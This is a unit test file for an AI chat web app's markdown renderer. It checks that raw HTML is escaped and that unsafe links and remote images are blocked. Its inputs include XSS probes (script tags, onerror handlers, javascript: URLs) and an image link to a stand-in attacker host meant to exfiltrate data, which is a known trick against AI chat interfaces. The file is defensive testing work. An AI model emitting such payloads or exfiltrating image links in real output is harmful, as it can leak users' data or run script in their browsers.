using BlazeHarness.Web.Services;

namespace BlazeHarness.Web.Tests.Unit.Services;

internal sealed class MarkdownRendererTests
{
    private readonly MarkdownRenderer _sut = new();

    [Test]
    public async Task ToHtml_BasicMarkdown_Renders()
    {
        // Act
        var html = _sut.ToHtml("# Title\n\nSome **bold** text.\n\n- one\n- two");

        // Assert
        await Assert.That(html)
            .Contains("<h1>Title</h1>")
            .And.Contains("<strong>bold</strong>")
            .And.Contains("<li>one</li>");
    }

    [Test]
    [Arguments("<script>alert(1)</script>")]
    [Arguments("<img src=x onerror=alert(1)>")]
    [Arguments("<div onclick=\"x()\">hi</div>")]
    public async Task ToHtml_RawHtml_IsEscaped(string input)
    {
        // Act
        var html = _sut.ToHtml(input);

        // Assert
        await Assert.That(html)
            .DoesNotContain("<script")
            .And.DoesNotContain("<img")
            .And.DoesNotContain("<div onclick")
            .And.Contains("&lt;");
    }

    [Test]
    [Arguments("[click](javascript:alert(1))")]
    [Arguments("[click](JaVaScRiPt:alert(1))")]
    [Arguments("[click](data:text/html;base64,AAAA)")]
    [Arguments("[click](vbscript:x)")]
    [Arguments("[click](/relative/path)")]
    [Arguments("<javascript:alert(1)>")]
    public async Task ToHtml_UnsafeLink_IsNotAnAnchor(string input)
    {
        // Act
        var html = _sut.ToHtml(input);

        // Assert
        await Assert.That(html).DoesNotContain("<a ");
        await Assert.That(html).DoesNotContain("href=");
    }

    [Test]
    public async Task ToHtml_UnsafeLink_KeepsVisibleText()
    {
        // Act
        var html = _sut.ToHtml("[click me](javascript:alert(1))");

        // Assert
        await Assert.That(html).Contains("click me");
    }

    [Test]
    [Arguments("[site](https://example.com/a?b=1)", "https://example.com/a?b=1")]
    [Arguments("[mail](mailto:a@example.com)", "mailto:a@example.com")]
    [Arguments("<https://example.com>", "https://example.com")]
    [Arguments("see https://example.com now", "https://example.com")]
    public async Task ToHtml_SafeLink_OpensSafelyInANewTab(string input, string href)
    {
        // Act
        var html = _sut.ToHtml(input);

        // Assert
        await Assert.That(html)
            .Contains($"href=\"{href}\"")
            .And.Contains("rel=\"noopener noreferrer nofollow\"")
            .And.Contains("target=\"_blank\"");
    }

    [Test]
    public async Task ToHtml_RemoteImage_BecomesALinkAndNeverAnImageTag()
    {
        // Act
        var html = _sut.ToHtml("![a chart](https://evil.example/steal?data=secret)");

        // Assert
        await Assert.That(html)
            .DoesNotContain("<img")
            .And.Contains("<a ")
            .And.Contains("a chart");
    }

    [Test]
    [Arguments("out/chart.png", "api/chats/s1/files?path=out%2Fchart.png")]
    [Arguments("/home/me/proj/chart.png", "api/chats/s1/files?path=%2Fhome%2Fme%2Fproj%2Fchart.png")]
    [Arguments("C:/proj/chart.png", "api/chats/s1/files?path=C%3A%2Fproj%2Fchart.png")]
    public async Task ToHtml_ImagePathWithAChat_PointsAtTheFolderEndpoint(string path, string expected)
    {
        // Act
        var html = _sut.ToHtml($"![a chart]({path})", "s1");

        // Assert
        await Assert.That(html)
            .Contains($"<img src=\"{expected}\"")
            .And.Contains("alt=\"a chart\"")
            .And.Contains("class=\"msg-image\"");
    }

    [Test]
    [Arguments("https://evil.example/a.png")]
    [Arguments("//evil.example/a.png")]
    [Arguments("data:image/png;base64,AAAA")]
    [Arguments("file:///etc/passwd")]
#pragma warning disable CA1054 // InlineData requires string constants.
    public async Task ToHtml_ImageThatIsAUrlWithAChat_IsNeverLoaded(string url)
#pragma warning restore CA1054
    {
        // Act
        var html = _sut.ToHtml($"![x]({url})", "s1");

        // Assert
        await Assert.That(html).DoesNotContain("<img");
    }

    [Test]
    public async Task ToHtml_ImagePathWithoutAChat_IsNeverLoaded()
    {
        // Act
        var html = _sut.ToHtml("![x](out/chart.png)");

        // Assert
        await Assert.That(html).DoesNotContain("<img");
    }

    [Test]
    public async Task ToHtml_ImageWithUnsafeUrl_ShowsOnlyAltText()
    {
        // Act
        var html = _sut.ToHtml("![alt text](javascript:alert(1))");

        // Assert
        await Assert.That(html)
            .DoesNotContain("<img")
            .And.DoesNotContain("<a ")
            .And.Contains("alt text");
    }

    [Test]
    public async Task ToHtml_AttributeSyntax_IsNotInterpreted()
    {
        // Act
        var html = _sut.ToHtml("[link](https://example.com){onclick=\"x()\"}");

        // Assert
        await Assert.That(html).DoesNotContain("onclick=\"x()\"");
    }

    [Test]
    public async Task ToHtml_CodeBlock_HasCopyButtonAndEscapedCode()
    {
        // Act
        var html = _sut.ToHtml("```csharp\nvar x = \"<b>\";\n```");

        // Assert
        await Assert.That(html)
            .Contains("data-copy")
            .And.Contains("language-csharp")
            .And.Contains("&lt;b&gt;");
    }

    [Test]
    public async Task ToHtml_Table_Renders()
    {
        // Act
        var html = _sut.ToHtml("| a | b |\n|---|---|\n| 1 | 2 |");

        // Assert
        await Assert.That(html).Contains("<table>");
        await Assert.That(html).Contains("<td>1</td>");
    }

    [Test]
    public async Task ToHtml_Empty_ReturnsEmpty()
    {
        // Act and assert
        await Assert.That(_sut.ToHtml(string.Empty)).IsEmpty();
    }

    [Test]
    public async Task ToCachedHtml_SameText_ReturnsSameResult()
    {
        // Act
        var first = _sut.ToCachedHtml("some **text**");
        var second = _sut.ToCachedHtml("some **text**");

        // Assert
        await Assert.That(second).IsEqualTo(first);
        await Assert.That(second).Contains("<strong>text</strong>");
    }

    [Test]
    public async Task ToCachedHtml_DifferentUiCultures_RendersCopyLabelForEachCulture()
    {
        // Arrange
        const string Code = "```csharp\nvar x = 1;\n```";
        var original = System.Globalization.CultureInfo.CurrentUICulture;
        try
        {
            // Act
            System.Globalization.CultureInfo.CurrentUICulture = System.Globalization.CultureInfo.GetCultureInfo("en");
            var en = _sut.ToCachedHtml(Code);
            System.Globalization.CultureInfo.CurrentUICulture = System.Globalization.CultureInfo.GetCultureInfo("ru");
            var ru = _sut.ToCachedHtml(Code);

            // Assert
            await Assert.That(ru).IsNotEqualTo(en);
        }
        finally
        {
            System.Globalization.CultureInfo.CurrentUICulture = original;
        }
    }

    [Test]
    public async Task ToCachedHtml_ManyDistinctTexts_StillRendersCorrectly()
    {
        // Act
        var results = Enumerable.Range(0, 600).Select(i => _sut.ToCachedHtml($"text {i}")).ToList();

        // Assert
        await Assert.That(results[0]).Contains("text 0");
        await Assert.That(results[599]).Contains("text 599");
        await Assert.That(_sut.ToCachedHtml("text 0")).Contains("text 0");
    }

    [Test]
    public async Task ToHtml_FencedCodeInKnownLanguage_IsColoredAndKeepsCopyButton()
    {
        // Act
        var html = _sut.ToHtml("```csharp\nclass A { }\n```");

        // Assert
        await Assert.That(html)
            .Contains("<code class=\"language-csharp\">")
            .And.Contains("tok-keyword")
            .And.Contains("data-copy");
    }

    [Test]
    public async Task ToHtml_FencedCodeInUnknownLanguage_IsShownAsPlainText()
    {
        // Act
        var html = _sut.ToHtml("```cobol\nIF A < B STOP RUN.\n```");

        // Assert
        await Assert.That(html).Contains("IF A &lt; B STOP RUN.");
        await Assert.That(html).DoesNotContain("tok-");
    }

    [Test]
    public async Task ToHtml_FencedCodeWithMarkup_CannotInjectElements()
    {
        // Act
        var html = _sut.ToHtml("```html\n<img src=x onerror=alert(1)>\n```");

        // Assert
        await Assert.That(html).DoesNotContain("<img");
    }
}
